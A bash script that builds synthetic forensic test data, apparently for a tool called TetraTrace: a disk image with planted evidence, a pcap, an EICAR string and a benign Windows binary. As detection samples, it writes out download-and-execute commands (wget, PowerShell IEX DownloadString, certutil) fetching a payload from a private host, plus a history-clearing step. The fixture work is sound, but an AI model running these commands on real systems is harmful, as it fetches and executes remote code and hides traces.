#!/usr/bin/env bash
# Regenerate the synthetic TetraTrace test files in this folder.
#
# Needs: mke2fs + debugfs (e2fsprogs), sfdisk (util-linux), python3 with scapy, zig.
# On NixOS:
#   nix shell --impure --expr 'with import <nixpkgs> {}; { inherit e2fsprogs util-linux zig;
#     py = python3.withPackages (p: [ p.scapy ]); }' e2fsprogs util-linux zig py -c ./generate.sh
set -euo pipefail
cd "$(dirname "$0")"
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT

mkdir -p disk network malware memory

# ---------------------------------------------------------------- disk
echo "[disk] building evidence tree"
root="$work/fsroot"
mkdir -p "$root"/home/alice/Documents "$root"/home/alice/.ssh "$root"/var/log "$root"/tmp/.cache "$root"/etc
printf 'Q3 budget draft\nMarketing: 120k\nR&D: 340k\n' > "$root/home/alice/Documents/budget.txt"
printf 'Meeting notes 2026-11-02\n- rotate VPN keys\n- review FTP server access\n' > "$root/home/alice/Documents/notes.txt"
printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITESTKEYONLY alice@workstation\n' > "$root/home/alice/.ssh/authorized_keys"
printf 'cd /tmp\nwget http://10.10.0.20/update/payload.ps1\nchmod +x payload.ps1\nhistory -c\n' > "$root/home/alice/.bash_history"
for i in $(seq 1 30); do
  printf 'Nov 23 10:%02d:01 workstation sshd[%d]: Failed password for root from 10.10.0.66 port 4%04d ssh2\n' "$i" $((1000+i)) "$i"
done > "$root/var/log/auth.log"
printf 'Nov 23 10:31:44 workstation sshd[1100]: Accepted password for alice from 10.10.0.66 port 41000 ssh2\n' >> "$root/var/log/auth.log"
printf 'TETRATRACE_TEST_STRING staged exfil list\n' > "$root/tmp/.cache/stage.txt"
printf 'workstation\n' > "$root/etc/hostname"
# The file below is deleted after the image is built, so fls shows it as deleted (*).
printf 'username,password\nalice,Summer2026!\nbob,Winter2025!\n' > "$root/home/alice/Documents/passwords.csv"

echo "[disk] creating 32 MB ext4 image: disk/evidence-ext4.img"
rm -f disk/evidence-ext4.img
mke2fs -q -t ext4 -L EVIDENCE -U 6a37b32a-0000-4000-8000-7e7a7a4ace00 -E root_owner=0:0 \
  -d "$root" disk/evidence-ext4.img 32M
debugfs -w -R "rm /home/alice/Documents/passwords.csv" disk/evidence-ext4.img >/dev/null 2>&1

echo "[disk] creating 40 MB MBR disk with the filesystem in partition 1: disk/evidence-mbr-disk.img"
rm -f disk/evidence-mbr-disk.img
truncate -s 40M disk/evidence-mbr-disk.img
printf 'label: dos\nstart=2048, size=65536, type=83\n' | sfdisk -q disk/evidence-mbr-disk.img
dd if=disk/evidence-ext4.img of=disk/evidence-mbr-disk.img bs=512 seek=2048 conv=notrunc status=none

# ---------------------------------------------------------------- network
echo "[network] generating network/suspicious-traffic.pcap"
python3 src/make_pcap.py network/suspicious-traffic.pcap >/dev/null

# ---------------------------------------------------------------- malware
echo "[malware] writing test files"
# EICAR anti-malware test string: harmless by design, but antivirus will flag it.
printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > malware/eicar-test.txt
printf 'harmless test file containing TETRATRACE_TEST_STRING for the custom YARA rule demo\n' > malware/yara-test-sample.txt
printf 'Weekly status: all systems nominal. Nothing to see here.\n' > malware/clean-document.txt
cat > malware/suspicious-script.txt <<'EOF'
# Inert text copy of a download-and-execute one-liner captured from logs.
# It is not executable as-is; kept as a detection sample.
logged_command = "powershell -enc SQBFAFgA..."  (truncated)
logged_command = "IEX (New-Object Net.WebClient).DownloadString('http://10.10.0.20/update/payload.ps1')"
logged_command = "certutil -urlcache -f http://10.10.0.20/update/payload.ps1 payload.ps1"
note = "Invoke-Expression was used to run the downloaded content"
EOF
echo "[malware] compiling harmless Windows test binary: malware/benign-test.exe"
zig cc -target x86_64-windows-gnu -O1 -s -o malware/benign-test.exe src/benign_pe.c
rm -f malware/benign-test.pdb
# The linker writes a content hash into the PE timestamp (shows as year 2050).
# Set a fixed, realistic compile time instead: 2026-11-20 03:14:00 UTC.
python3 - malware/benign-test.exe <<'EOF'
import struct, sys
from datetime import datetime, timezone
path = sys.argv[1]
data = bytearray(open(path, "rb").read())
pe = struct.unpack_from("<I", data, 0x3C)[0]          # e_lfanew -> "PE\0\0"
stamp = int(datetime(2026, 11, 20, 3, 14, tzinfo=timezone.utc).timestamp())
struct.pack_into("<I", data, pe + 8, stamp)            # FILE_HEADER.TimeDateStamp
open(path, "wb").write(data)
EOF

# ---------------------------------------------------------------- memory
if [ ! -e memory/winxp-sp3.vmem ]; then
  echo "[memory] no memory image here. Copy a real dump to memory/ (see README.md)."
fi

echo "done"
